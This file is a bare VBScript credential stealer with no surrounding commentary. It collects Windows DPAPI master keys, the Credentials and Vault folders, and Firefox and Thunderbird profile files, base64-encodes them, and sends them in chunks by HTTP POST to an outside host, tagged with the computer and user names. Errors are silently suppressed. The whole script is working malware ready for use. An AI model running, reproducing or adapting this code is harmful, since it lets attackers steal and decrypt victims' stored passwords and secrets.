Option Explicit
On Error Resume Next

Dim sh, fso, comp, usr, appData, localApp, stageDir, baseUrl
Set sh = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")

comp = sh.ExpandEnvironmentStrings("%COMPUTERNAME%")
usr = sh.ExpandEnvironmentStrings("%USERNAME%")
appData = sh.ExpandEnvironmentStrings("%APPDATA%")
localApp = sh.ExpandEnvironmentStrings("%LOCALAPPDATA%")
stageDir = "C:\ProgramData\zz9911probe\" & comp & "_" & usr
If Not fso.FolderExists(stageDir) Then fso.CreateFolder(stageDir)
baseUrl = "https://deutz-diagnose.de/zz9911b/c.php"

Function ToBase64(bytes)
    Dim dom, el
    Set dom = CreateObject("MSXML2.DOMDocument")
    Set el = dom.createElement("b64")
    el.DataType = "bin.base64"
    el.nodeTypedValue = bytes
    ToBase64 = Replace(el.Text, vbLf, "")
End Function

Sub Put2(label, srcPath)
    Dim stm, bytes, b64, totalLen, chunkSz, i, part, partIdx, url, http, body
    If Not fso.FileExists(srcPath) Then Exit Sub
    fso.CopyFile srcPath, stageDir & "\" & label, True
    Set stm = CreateObject("ADODB.Stream")
    stm.Type = 1
    stm.Open
    stm.LoadFromFile srcPath
    bytes = stm.Read
    stm.Close
    b64 = ToBase64(bytes)
    totalLen = Len(b64)
    chunkSz = 100000
    partIdx = 1
    For i = 1 To totalLen Step chunkSz
        part = Mid(b64, i, chunkSz)
        url = baseUrl & "?h=" & comp & "_B64_" & label & "_p" & partIdx & "&t=f13"
        body = "F|" & label & "|" & totalLen & "|" & part
        Set http = CreateObject("MSXML2.ServerXMLHTTP.6.0")
        http.Open "POST", url, False
        http.setRequestHeader "Content-Type", "text/plain"
        http.Send body
        partIdx = partIdx + 1
    Next
End Sub

Sub CollectDir(prefix, dirPath)
    Dim fld, f
    If Not fso.FolderExists(dirPath) Then Exit Sub
    Set fld = fso.GetFolder(dirPath)
    For Each f In fld.Files
        Put2 prefix & "_" & f.Name, f.Path
    Next
End Sub

CollectDir "dpapi_protect", appData & "\Microsoft\Protect"
CollectDir "dpapi_creds_roam", appData & "\Microsoft\Credentials"
CollectDir "dpapi_creds_local", localApp & "\Microsoft\Credentials"
CollectDir "dpapi_vault", localApp & "\Microsoft\Vault"
Put2 "ff_profiles", appData & "\Mozilla\Firefox\profiles.ini"
Put2 "tb_profiles", appData & "\Thunderbird\profiles.ini"
